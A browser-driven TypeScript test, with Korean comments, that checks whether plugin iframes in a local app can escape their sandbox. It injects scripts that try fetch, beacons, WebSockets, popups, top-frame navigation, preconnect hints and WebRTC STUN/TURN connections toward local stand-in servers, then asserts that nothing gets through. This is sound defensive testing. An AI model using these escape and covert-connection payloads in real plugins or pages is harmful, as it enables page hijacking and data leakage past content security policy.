// 플러그인 화면의 격리를 실제 브라우저로 본다(rawdev 2026-11-25 "플러그인 iframe 내부에 제작자가 임의로 광고를 넣거나 사용자 홈페이지
// 납치를 할 수 있을까?", "확인하기"). npm test 에는 넣지 않는다.
//   node --import tsx tests/browser/plugin-isolation.check.mts
// 시작 틀로 만든 시험용 플러그인 둘의 화면에 "밖으로 나가려는" 스크립트를 붙인다. 바깥 사이트 구실을 하는 서버를 다른 포트에 켜고, 그
// 서버에 요청이 하나도 닿지 않았는지, 호스트 화면의 주소가 그대로인지, 새 창이 열리지 않았는지, 플러그인 틀이 바깥 주소로 옮겨 가지
// 않았는지를 본다. 시도가 실제로 돌았다는 것은 플러그인 화면이 호스트를 거쳐 작업에 적은 줄로 확인한다.
// 셋째 플러그인은 CSP 가 다루지 않는 통로를 해 본다(2026-12-25). 미리 연결하기(preconnect 등)와 WebRTC 다. 요청이 없어도 연결만으로 새므로
// 시도마다 TCP 나 UDP 포트를 따로 두고, 이름 찾기(dns-prefetch)는 브라우저의 통신 기록(net log)으로 본다. 막는 것은 코어가 화면 파일에
// 다는 Connection-Allowlist 머리글이고 Chrome 152 부터 있다(Edge 는 159 에서 확인). 그것이 없는 버전에서는 이 단계가 실패한다.
// Edge 나 Chrome 이 필요하다. 다른 곳에 있으면 AIC_BROWSER 에 경로를 적는다. 브라우저 조종 포트는 AIC_DEBUG_PORT(기본 4391)다.
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';
import { newPlugin } from '../../packages/cli/src/plugins.ts';
import { startCore } from '../../packages/core/src/start.ts';
import { choose } from '../e2e/start-helper.ts';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const DEBUG = Number(process.env.AIC_DEBUG_PORT ?? 4391);
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

const BROWSERS = [
  process.env.AIC_BROWSER,
  'C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe',
  'C:/Program Files/Microsoft/Edge/Application/msedge.exe',
  'C:/Program Files/Google/Chrome/Application/chrome.exe',
  'C:/Program Files (x86)/Google/Chrome/Application/chrome.exe',
  '/usr/bin/google-chrome',
  '/usr/bin/chromium',
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
].filter((p): p is string => Boolean(p));
const browserPath = BROWSERS.find((p) => fs.existsSync(p));
if (!browserPath) {
  console.error('Edge 나 Chrome 을 찾지 못했다. AIC_BROWSER 에 경로를 적는다');
  process.exit(2);
}

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'aic-isolation-'));
const data = path.join(tmp, 'data');
const pluginsDir = path.join(tmp, 'plugins');
fs.mkdirSync(pluginsDir, { recursive: true });

// ---- 바깥 사이트 구실을 하는 서버. 닿은 요청을 모두 적는다 ----
const hits: string[] = [];
const outside = http.createServer((req, res) => {
  hits.push(`${req.method} ${req.url}`);
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'access-control-allow-origin': '*' });
  res.end('<!doctype html><title>OUTSIDE</title><h1>OUTSIDE PAGE</h1>');
});
outside.on('upgrade', (req, socket) => {
  hits.push(`UPGRADE ${req.url}`);
  socket.destroy();
});
await new Promise<void>((r) => outside.listen(0, '127.0.0.1', r));
const EXT = `http://127.0.0.1:${(outside.address() as { port: number }).port}`;

// ---- 요청 없이 연결만으로 새는 통로. 시도마다 포트가 따로라 무엇이 닿았는지 안다. plugin 은 플러그인 화면, control 은 격리 밖의 대조 화면이다 ----
const HINTS = ['preconnect', 'prefetch', 'preload', 'modulepreload', 'prerender'];
const TCP = [...HINTS, 'speculation', 'preconnect-srcdoc', 'turn-tcp'];
const UDP = ['stun', 'stun-srcdoc', 'stun-blank'];
type Side = 'plugin' | 'control';
const reached: Record<Side, Set<string>> = { plugin: new Set(), control: new Set() };
const listeners: Array<{ close(): unknown }> = [];
async function listenAll(side: Side): Promise<Record<string, number>> {
  const ports: Record<string, number> = {};
  for (const name of TCP) {
    const server = net.createServer((socket) => {
      reached[side].add(name);
      socket.on('error', () => undefined);
      socket.destroy();
    });
    await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
    ports[name] = (server.address() as net.AddressInfo).port;
    listeners.push(server);
  }
  for (const name of UDP) {
    const socket = dgram.createSocket('udp4');
    socket.on('message', () => reached[side].add(name));
    await new Promise<void>((r) => socket.bind(0, '127.0.0.1', r));
    ports[name] = socket.address().port;
    listeners.push(socket);
  }
  return ports;
}
const dnsName = (side: Side) => `aic-${side}-dns.invalid`;
/** 두 화면에서 똑같이 도는 시도. 돈 시도의 이름을 돌려준다(뒤의 ! 는 던졌다는 표시). */
const quietAttack = (side: Side, ports: Record<string, number>) => `async () => {
  const P = ${JSON.stringify(ports)};
  const at = (name) => 'http://127.0.0.1:' + P[name] + '/' + name;
  const tried = [];
  const attempt = async (name, fn) => { try { await fn(); tried.push(name); } catch (e) { tried.push(name + '!'); } };
  const link = (rel, href) => { const l = document.createElement('link'); l.rel = rel; if (rel === 'preload') l.as = 'image'; l.href = href; document.head.append(l); };
  const call = (RTC, urls) => { const p = new RTC({ iceServers: [{ urls, username: 'u', credential: 'c' }] }); p.createDataChannel('x'); (window.calls ??= []).push(p); return p.setLocalDescription(); };
  const inside = (html) => { const f = document.createElement('iframe'); if (html) f.srcdoc = html; document.body.append(f); return f; };
  for (const rel of ${JSON.stringify(HINTS)}) await attempt(rel, () => link(rel, at(rel)));
  await attempt('dns-prefetch', () => link('dns-prefetch', 'http://${dnsName(side)}/'));
  await attempt('speculation', () => { const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ urls: [at('speculation')], eagerness: 'immediate' }] }); document.head.append(s); });
  await attempt('preconnect-srcdoc', () => { inside('<link rel=preconnect href="' + at('preconnect-srcdoc') + '">'); });
  await attempt('stun', () => call(RTCPeerConnection, 'stun:127.0.0.1:' + P.stun));
  await attempt('turn-tcp', () => call(RTCPeerConnection, 'turn:127.0.0.1:' + P['turn-tcp'] + '?transport=tcp'));
  await attempt('stun-srcdoc', () => { inside('<script>const p = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:' + P['stun-srcdoc'] + '" }] }); p.createDataChannel("x"); p.setLocalDescription();<\\/script>'); });
  await attempt('stun-blank', () => call(inside().contentWindow.RTCPeerConnection, 'stun:127.0.0.1:' + P['stun-blank']));
  await new Promise((r) => setTimeout(r, 4000));
  return tried;
}`;
const pluginPorts = await listenAll('plugin');
const controlPorts = await listenAll('control');
const netLog = path.join(tmp, 'net-log.json');

// ---- 시험용 플러그인 셋. 시작 틀의 화면 끝에 나가려는 스크립트를 붙인다 ----
// escape: 밖에서 받기, 새 창, 맨 위 화면 옮기기, 저장소 읽기를 해 보고, 호스트를 거쳐 "tried ..." 줄을 적은 뒤, 자기 틀을 바깥 주소로 옮긴다.
// meta: "meta" 줄을 적은 뒤 meta refresh 와 location.replace 로 자기 틀을 바깥 주소로 옮긴다.
// quiet: 요청 없이 연결만 하는 시도를 하고 "reached for ..." 줄을 적는다.
const attack = (mode: 'escape' | 'meta' | 'quiet') => `
<script>
(async () => {
  const EXT = ${JSON.stringify(EXT)};
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  await wait(1500);
  const tried = [];
  const attempt = (name, fn) => { try { fn(); tried.push(name); } catch (e) { tried.push(name + '!'); } };
  const click = (target, where) => { const a = document.createElement('a'); a.href = EXT + where; if (target) a.target = target; document.body.append(a); a.click(); };
  const form = (target, where, method) => { const f = document.createElement('form'); f.action = EXT + where; f.method = method; if (target) f.target = target; document.body.append(f); f.submit(); };
  if (${JSON.stringify(mode)} === 'escape') {
    attempt('fetch', () => { fetch(EXT + '/fetch', { mode: 'no-cors' }).catch(() => {}); });
    attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', EXT + '/xhr'); x.send(); });
    attempt('img', () => { new Image().src = EXT + '/img'; });
    attempt('beacon', () => { navigator.sendBeacon(EXT + '/beacon', 'x'); });
    attempt('script', () => { const s = document.createElement('script'); s.src = EXT + '/script.js'; document.head.append(s); });
    attempt('css', () => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = EXT + '/style.css'; document.head.append(l); });
    attempt('frame', () => { const f = document.createElement('iframe'); f.src = EXT + '/frame'; document.body.append(f); });
    attempt('ws', () => { new WebSocket(EXT.replace('http', 'ws') + '/ws'); });
    attempt('open', () => { window.open(EXT + '/popup', '_blank'); });
    attempt('ablank', () => click('_blank', '/a-blank'));
    attempt('atop', () => click('_top', '/a-top'));
    attempt('formblank', () => form('_blank', '/form-blank', 'get'));
    attempt('formtop', () => form('_top', '/form-top', 'post'));
    attempt('top', () => { window.top.location = EXT + '/top'; });
    attempt('parent', () => { window.parent.location.href = EXT + '/parent'; });
    attempt('store', () => { localStorage.setItem('x', '1'); });
    attempt('cookie', () => { document.cookie = 'x=1'; if (!document.cookie) throw new Error('no cookie'); });
    attempt('dom', () => { void window.parent.document.body; });
    await wait(1500);
    // 시도가 돌았다는 표시. 호스트를 거쳐 작업에 줄을 적는다(시작 틀의 send)
    await send([{ op: 'item.add', input: { title: 'tried ' + tried.join(' ') } }]);
    await wait(1200);
    attempt('formself', () => form('', '/form-self', 'get'));
    await wait(500);
    location.href = EXT + '/self';
  } else if (${JSON.stringify(mode)} === 'quiet') {
    const done = await (${quietAttack('plugin', pluginPorts)})();
    await send([{ op: 'item.add', input: { title: 'reached for ' + done.join(' ') } }]);
  } else {
    await send([{ op: 'item.add', input: { title: 'meta' } }]);
    await wait(1200);
    const m = document.createElement('meta');
    m.httpEquiv = 'refresh';
    m.content = '0;url=' + EXT + '/meta';
    document.head.append(m);
    await wait(1500);
    location.replace(EXT + '/replace');
  }
})();
</script>
`;
for (const mode of ['escape', 'meta', 'quiet'] as const) {
  const dir = path.join(pluginsDir, `plugin-${mode}`);
  newPlugin(path.join(root, 'packages/cli/template/plugin'), `rawdev.${mode}`, dir, { title: mode });
  const ui = path.join(dir, 'ui', 'index.html');
  const html = fs.readFileSync(ui, 'utf8');
  assert.ok(html.includes('</body>'), '시작 틀의 화면에 </body> 가 있다');
  fs.writeFileSync(ui, html.replace('</body>', `${attack(mode)}</body>`));
}

// ---- 코어, AI 연결, 작업 셋 ----
const coreLines: string[] = [];
const core = await startCore({ port: 0, data, language: 'ko', pluginDirs: [pluginsDir], log: (l) => coreLines.push(l), error: (l) => coreLines.push(l) });
const U = core.url;
const ai = new Client({ name: 'isolation-check', version: '1' });
await ai.connect(new StreamableHTTPClientTransport(new URL(`${U}/mcp`), { requestInit: { headers: { Authorization: `Bearer ${core.keys.ai}` } } }));
const tool = async (name: string, args: Record<string, unknown>) => {
  const r = (await ai.callTool({ name, arguments: args })) as { structuredContent?: Record<string, unknown>; content?: Array<{ text?: string }> };
  if (r.structuredContent) return r.structuredContent;
  const text = r.content?.[0]?.text ?? '';
  try {
    return JSON.parse(text) as Record<string, unknown>;
  } catch {
    return { text };
  }
};
const human = async (p: string) => (await fetch(`${U}${p}`, { headers: { authorization: `Bearer ${core.keys.human}` } })).json() as Promise<Record<string, unknown>>;
const makeWork = async (mode: string) => {
  const made = await choose(U, core.keys.human, await tool('create_document', { plugin: `rawdev.${mode}`, title: `격리 점검 ${mode}` }));
  assert.equal(made.ok, true, JSON.stringify(made));
  return made.documentId;
};
const docs = { escape: await makeWork('escape'), meta: await makeWork('meta'), quiet: await makeWork('quiet') };
/** 작업에 적힌 줄의 글. AI 의 read_concept 로 읽는다. */
const conceptText = async (doc: string) => JSON.stringify(await tool('read_concept', { document: doc }));

// ---- 브라우저 ----
const browser = spawn(browserPath, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${path.join(tmp, 'profile')}`, `--remote-debugging-port=${DEBUG}`, `--log-net-log=${netLog}`, '--window-size=1300,900', 'about:blank'], { stdio: 'ignore' });
let ws: WebSocket | null = null;
let id = 0;
const waiting = new Map<number, (m: { error?: { message: string }; result?: unknown }) => void>();
const consoleLines: string[] = [];
function send<T = Record<string, unknown>>(method: string, params: Record<string, unknown> = {}): Promise<T> {
  return new Promise((resolve, reject) => {
    const i = ++id;
    waiting.set(i, (m) => (m.error ? reject(new Error(`${method}: ${m.error.message}`)) : resolve(m.result as T)));
    ws!.send(JSON.stringify({ id: i, method, params }));
  });
}
async function waitFor<T>(fn: () => Promise<T> | T, what: string, ms = 15000): Promise<T> {
  const end = Date.now() + ms;
  let last: unknown;
  while (Date.now() < end) {
    try {
      const v = await fn();
      if (v) return v;
    } catch (e) {
      last = e;
    }
    await sleep(100);
  }
  throw new Error(`기다리다 끝남: ${what}${last ? ` (${(last as Error).message})` : ''}`);
}
const hostEval = async <T>(expression: string): Promise<T> => {
  const r = await send<{ result: { value: T }; exceptionDetails?: { text: string } }>('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true });
  if (r.exceptionDetails) throw new Error(r.exceptionDetails.text);
  return r.result.value;
};
/** 브라우저가 가진 모든 대상(화면, 따로 도는 틀)의 주소. 격리된 틀은 화면의 틀 목록에 없고 여기에 나올 수 있다. */
const targets = async (): Promise<string[]> => {
  const t = await send<{ targetInfos: Array<{ type: string; url: string }> }>('Target.getTargets');
  return t.targetInfos.filter((x) => /^https?:/.test(x.url)).map((x) => `${x.type} ${x.url}`);
};
/** 호스트 화면 아래의 틀(플러그인 화면)의 주소들. */
const childFrames = async (): Promise<string[]> => {
  const t = await send<{ frameTree: { childFrames?: Array<{ frame: { url: string; unreachableUrl?: string } }> } }>('Page.getFrameTree');
  return (t.frameTree.childFrames ?? []).map((c) => `${c.frame.url}${c.frame.unreachableUrl ? ` (닿지 못함: ${c.frame.unreachableUrl})` : ''}`);
};
const pages = async (): Promise<string[]> => {
  const t = (await (await fetch(`http://127.0.0.1:${DEBUG}/json`)).json()) as Array<{ type: string; url: string }>;
  return t.filter((x) => x.type === 'page' && /^https?:/.test(x.url)).map((x) => x.url);
};

/** 통신 기록에서 브라우저가 찾은 이름들. HOST_RESOLVER 로 시작하는 일의 host 만 본다. */
function lookedUp(text: string): Set<string> {
  const lines = text.split('\n');
  const types = (JSON.parse(`${lines[0].replace(/,\s*$/, '')}}`) as { constants: { logEventTypes: Record<string, number> } }).constants.logEventTypes;
  const resolver = new Set(Object.entries(types).filter(([n]) => n.startsWith('HOST_RESOLVER')).map(([, v]) => v));
  const out = new Set<string>();
  for (const l of lines.slice(1)) {
    if (!l.includes('.invalid')) continue;
    const e = JSON.parse(l.replace(/[\],\s]+$/, '')) as { type: number; params?: { host?: string } };
    const name = /aic-[a-z]+-dns\.invalid/.exec(e.params?.host ?? '')?.[0];
    if (name && resolver.has(e.type)) out.add(name);
  }
  return out;
}

let exitCode = 0;
const results: string[] = [];
async function step(name: string, fn: () => Promise<void>) {
  try {
    await fn();
    results.push(`통과  ${name}`);
  } catch (e) {
    exitCode = 1;
    results.push(`실패  ${name}: ${(e as Error).message}`);
  }
  console.log(results.at(-1));
}

try {
  const list = await waitFor(async () => {
    const t = (await (await fetch(`http://127.0.0.1:${DEBUG}/json`)).json()) as Array<{ type: string; webSocketDebuggerUrl: string }>;
    return t.find((x) => x.type === 'page') ? t : null;
  }, '브라우저');
  ws = new WebSocket(list.find((t) => t.type === 'page')!.webSocketDebuggerUrl);
  await new Promise((r) => {
    ws!.onopen = r;
  });
  ws.onmessage = (e) => {
    const m = JSON.parse(String(e.data)) as { id?: number; method?: string; params?: { entry?: { text: string }; args?: Array<{ value?: unknown }> } };
    if (m.id && waiting.has(m.id)) {
      waiting.get(m.id)!(m as never);
      waiting.delete(m.id);
    } else if (m.method === 'Log.entryAdded' && m.params?.entry) consoleLines.push(m.params.entry.text);
  };
  await send('Page.enable');
  await send('Runtime.enable');
  await send('Log.enable');

  const hostUrl = `${U}/#key=${core.keys.human}`;
  /** 호스트 화면에서 그 작업을 연다. 화면은 마지막에 연 작업을 sessionStorage 에서 읽는다. */
  const openWork = async (doc: string) => {
    await send('Page.navigate', { url: hostUrl });
    await waitFor(() => hostEval<boolean>(`document.readyState === 'complete'`), '호스트 화면');
    await hostEval(`(sessionStorage.setItem('aic-document', ${JSON.stringify(doc)}), true)`);
    await send('Page.navigate', { url: `${U}/` });
    await send('Page.navigate', { url: hostUrl });
    await waitFor(() => hostEval<boolean>(`(document.getElementById('view')?.getAttribute('src') ?? '').includes('/plugin/')`), '플러그인 화면이 올라옴', 20000);
  };

  await step('나가려는 시도가 실제로 돌았다(플러그인 화면이 호스트를 거쳐 줄을 적음)', async () => {
    await openWork(docs.escape);
    const text = await waitFor(async () => {
      const t = await conceptText(docs.escape);
      return t.includes('tried ') ? t : null;
    }, '"tried" 줄', 25000);
    const line = /tried [a-z! ]+/.exec(text)?.[0] ?? '';
    console.log(`      ${line}`);
    for (const name of ['fetch', 'img', 'open', 'top', 'parent', 'atop', 'formtop']) assert.ok(line.includes(name), `${name} 을 해 보았다: ${line}`);
    // 저장소, 쿠키, 호스트 화면의 DOM 은 읽으려 하면 던진다(이름 뒤의 ! 가 던졌다는 표시)
    for (const name of ['store!', 'cookie!', 'dom!']) assert.ok(line.includes(name), `${name}: ${line}`);
  });

  await step('바깥 서버에 요청이 하나도 닿지 않았다(받기, 그림, 스크립트, 틀, 새 창, 양식, 맨 위 화면 옮기기)', async () => {
    await sleep(3500);
    assert.deepEqual(hits, [], `닿은 요청: ${hits.join(', ')}`);
  });

  await step('호스트 화면의 주소가 그대로이고 새 창이 열리지 않았다', async () => {
    assert.equal(await hostEval<string>('location.origin'), new URL(U).origin);
    const open = await pages();
    assert.equal(open.length, 1, `열린 화면: ${open.join(', ')}`);
    assert.ok(!open.some((u) => u.startsWith(EXT)), open.join(', '));
  });

  await step('플러그인 틀이 스스로 바깥 주소로 옮겨 가지 못했다(location.href, 자기 틀로 보내는 양식)', async () => {
    const frames = [...(await childFrames()), ...(await targets())];
    console.log(`      틀과 대상: ${frames.join(' | ')}`);
    // 막힌 뒤에도 틀의 주소 표시는 시도한 주소로 남는다(브라우저가 그 틀에 막았다는 화면을 띄운다). 그래서 주소가 아니라 바깥 서버에 요청이
    // 닿았는지와 브라우저가 막았다고 알린 줄로 본다
    assert.ok(consoleLines.some((l) => l.includes("frame-src 'self'") && l.includes('blocked')), '브라우저가 frame-src 로 막았다고 알린다');
    assert.deepEqual(hits, [], `닿은 요청: ${hits.join(', ')}`);
  });

  await step('meta refresh 와 location.replace 로도 옮겨 가지 못했다', async () => {
    await openWork(docs.meta);
    await waitFor(async () => (await conceptText(docs.meta)).includes('meta'), '"meta" 줄', 25000);
    await sleep(5000);
    const frames = [...(await childFrames()), ...(await targets())];
    console.log(`      틀과 대상: ${frames.join(' | ')}`);
    // 막힌 뒤에도 틀의 주소 표시는 시도한 주소로 남는다(브라우저가 그 틀에 막았다는 화면을 띄운다). 그래서 주소가 아니라 바깥 서버에 요청이
    // 닿았는지와 브라우저가 막았다고 알린 줄로 본다
    assert.ok(consoleLines.some((l) => l.includes("frame-src 'self'") && l.includes('blocked')), '브라우저가 frame-src 로 막았다고 알린다');
    assert.deepEqual(hits, [], `닿은 요청: ${hits.join(', ')}`);
    assert.equal(await hostEval<string>('location.origin'), new URL(U).origin);
    assert.equal((await pages()).length, 1);
  });

  await step('미리 연결하기와 WebRTC 로도 바깥 포트에 닿지 못했다', async () => {
    await openWork(docs.quiet);
    const text = await waitFor(async () => {
      const t = await conceptText(docs.quiet);
      return t.includes('reached for ') ? t : null;
    }, '"reached for" 줄', 30000);
    const line = /reached for [a-z! -]+/.exec(text)?.[0] ?? '';
    console.log(`      ${line}`);
    for (const name of [...TCP, ...UDP, 'dns-prefetch']) assert.ok(line.includes(name), `${name} 을 해 보았다: ${line}`);
    console.log(`      플러그인 화면에서 닿은 것: ${[...reached.plugin].join(', ') || '없음'}`);
    assert.deepEqual([...reached.plugin], [], '닿은 포트가 있다');
  });

  await step('대조: 격리 밖에서는 같은 시도가 바깥 포트에 닿는다', async () => {
    await send('Page.navigate', { url: `${EXT}/quiet-control` });
    await waitFor(() => hostEval<boolean>(`document.title === 'OUTSIDE' && document.readyState === 'complete'`), '대조 화면');
    await hostEval(`(${quietAttack('control', controlPorts)})()`);
    console.log(`      대조 화면에서 닿은 것: ${[...reached.control].join(', ')}`);
    for (const name of ['preconnect', 'preconnect-srcdoc', ...UDP]) assert.ok(reached.control.has(name), `${name} 이 닿는다`);
    hits.length = 0;
  });

  await step('대조: 격리 밖에서는 같은 브라우저가 바깥 서버에 닿는다(점검이 닿은 요청을 적는다는 확인)', async () => {
    assert.deepEqual(hits, []);
    await send('Target.createTarget', { url: `${EXT}/control` });
    await waitFor(() => hits.some((h) => h.includes('/control')), '대조 요청');
  });

  // 통신 기록은 브라우저를 닫아야 다 적힌다. 화면이 부른 이름 찾기만 적히므로 이름이 있는지로 본다
  await step('dns-prefetch 로 이름을 찾지 않았다(대조 화면의 이름은 찾았다)', async () => {
    const closed = new Promise((r) => browser.once('exit', r));
    await Promise.race([send('Browser.close').catch(() => undefined), sleep(1500)]);
    await Promise.race([closed, sleep(5000)]);
    const looked = lookedUp(fs.readFileSync(netLog, 'utf8'));
    assert.ok(looked.has(dnsName('control')), `대조 화면의 이름을 찾는다: ${[...looked].join(', ')}`);
    assert.ok(!looked.has(dnsName('plugin')), '플러그인 화면의 이름을 찾았다');
  });

  const blocked = consoleLines.filter((l) => /Content Security Policy|sandbox|Blocked|blocked/i.test(l));
  console.log(`브라우저가 막았다고 알린 줄 ${blocked.length}개. 처음 몇 개:`);
  for (const l of [...new Set(blocked.map((x) => x.slice(0, 170)))].slice(0, 10)) console.log(`      ${l}`);
} catch (e) {
  exitCode = 1;
  console.log(`중단: ${(e as Error).message}`);
} finally {
  console.log(`\n${results.filter((r) => r.startsWith('통과')).length} 통과, ${results.filter((r) => r.startsWith('실패')).length} 실패`);
  if (ws) await Promise.race([send('Browser.close').catch(() => undefined), sleep(1500)]);
  browser.kill();
  await ai.close().catch(() => undefined);
  await core.close().catch(() => undefined);
  outside.close();
  for (const l of listeners) l.close();
  setTimeout(() => {
    try {
      fs.rmSync(tmp, { recursive: true, force: true });
    } catch {
      // 브라우저가 파일을 놓기 전이면 임시 폴더는 남는다
    }
    process.exit(exitCode);
  }, 500);
}
